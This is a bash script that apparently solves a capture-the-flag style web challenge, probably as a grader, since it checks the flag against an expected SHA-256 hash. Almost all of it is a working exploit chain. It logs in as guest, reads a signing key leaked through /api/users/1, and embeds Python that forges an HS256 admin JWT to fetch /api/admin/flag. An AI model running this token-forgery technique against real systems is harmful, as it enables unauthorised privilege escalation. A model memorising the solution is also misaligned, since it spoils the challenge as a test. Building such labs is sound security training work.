#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: Login as guest
GUEST_TOKEN=$(curl -sS -X POST "${BASE_URL}/api/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"guest","password":"guest123"}' | python3 -c "import json,sys; print(json.load(sys.stdin)['token'])")

# Step 2: Query /api/users/1 to inspect leaked signing key
ADMIN_NOTE=$(curl -sS -H "Authorization: Bearer ${GUEST_TOKEN}" "${BASE_URL}/api/users/1" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['internal_note'])")

# Step 3: Sign admin token using leaked key and query /api/admin/flag
ADMIN_TOKEN=$(python3 - "${ADMIN_NOTE}" <<'PY'
import base64, hashlib, hmac, json, re, sys
note = sys.argv[1]
m = re.search(r'\(([^)]+)\)', note)
if not m:
    sys.exit(1)
secret = m.group(1).encode()
def b64u(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(',', ':')).encode()).rstrip(b'=').decode()
h = b64u({'alg': 'HS256', 'typ': 'JWT'})
p = b64u({'sub': 1, 'username': 'admin', 'role': 'admin'})
s = base64.urlsafe_b64encode(hmac.new(secret, f'{h}.{p}'.encode(), hashlib.sha256).digest()).rstrip(b'=').decode()
print(f'{h}.{p}.{s}')
PY
)

FLAG=$(curl -sS -H "Authorization: Bearer ${ADMIN_TOKEN}" "${BASE_URL}/api/admin/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
